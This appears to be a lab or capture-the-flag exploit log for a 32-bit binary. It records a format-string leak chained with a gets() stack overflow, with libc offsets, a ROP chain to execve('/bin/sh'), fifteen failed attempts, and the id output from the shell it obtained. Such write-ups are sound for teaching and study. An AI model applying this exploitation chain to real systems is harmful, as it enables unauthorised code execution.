started_at: 1796177031.500640902
shell_at: 1796177302.742003602

# Exploit log — ./fmt (32-bit i386, NX, non-PIE, dynamically linked)

Vulnerability chain in `vuln()`:
1. `printf(buf)` on a 100-byte `fgets` buffer  -> format-string leak (no `%s`, only `%p` used).
2. `gets(buf)` into the same 0x6c-byte buffer  -> stack overflow.

Saved EIP offset = 0x6c + 4 = 112 bytes.

Leak primitives used:
- `%2$p` -> `_IO_2_1_stdin_` = libc_base + 0x2365a0
- `%6$p` -> stack anchor; buffer address = value - 0x5c

Final ROP (execve, no return needed):
- `execve@libc` = libc_base + 0xea300
- `"/bin/sh"`  = libc_base + 0x1cb167
- ret gadget    = 0x0804901f
- argv array `[binsh, NULL]` at buffer+200; envp = NULL (stack argv via `%6$p` leak)

## Attempts

failed_exploit_attempts: 15

Transport ended as a **raw pty** (needed so control bytes in the binary payload are not
mangled by the tty line discipline; the non-raw attempts were the core blocker).

| # | payload tried | failure | single numeric value changed afterwards |
|---|---|---|---|
| 1 | pipe + system chain, ret-gadgets k=0 | no shell output | transport flag 0 -> 1 (pty) |
| 2 | pty + system chain, k=0 | SIGSEGV | k: 0 -> 1 |
| 3 | pty + system chain, k=1 | SIGSEGV | k: 1 -> 0 |
| 4 | system chain, k=0 | SIGSEGV | k: 0 -> 1 |
| 5 | system chain, k=1 | SIGSEGV | k: 1 -> 0 |
| 6 | system chain, k=0 | SIGSEGV | k: 0 -> 1 |
| 7 | system chain, k=1 | SIGSEGV | k: 1 -> 2 |
| 8 | system chain, k=2 | SIGSEGV | k: 2 -> 3 |
| 9 | system chain, k=3 | SIGSEGV | libc offset 0x53d20 (system) -> 0xea300 (execve) |
| 10 | execve, argv=NULL, k=0 | SIGSEGV | k: 0 -> 1 |
| 11 | execve, argv=NULL, k=1 | SIGSEGV | k: 1 -> 2 |
| 12 | execve, argv=NULL, k=2 | SIGSEGV | k: 2 -> 3 |
| 13 | execve, argv=NULL, k=3 | SIGSEGV | argv: 0x0 -> buf+200 |
| 14 | execve, argv=buf+200 (non-raw pty) | SIGSEGV | argv delta 0x00 -> 0x5c (leak6-based buf) |
| 15 | execve, argv=0x0804c01c (empty argv) | sh exits (poll=0) | argv: 0x0804c01c -> buf+200 |

Success: attempt 16 — raw pty, `buf = %6$p - 0x5c`, `argv = buf + 200`, `execve("/bin/sh", argv, NULL)`.

Successful run values:
```
leak2=0xf7ec15a0  leak6=0xffb181a8
libc_base=0xf7c8b000  execve=0xf7d75300  binsh=0xf7e56167
buf=0xffb1814c  argv=0xffb18214
```

## Final `id` output

```
$ id
uid=1000(r1muru) gid=1000(r1muru) groups=1000(r1muru),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),100(users),106(docker)
```

Exploit script: `t8.py` (final, works).
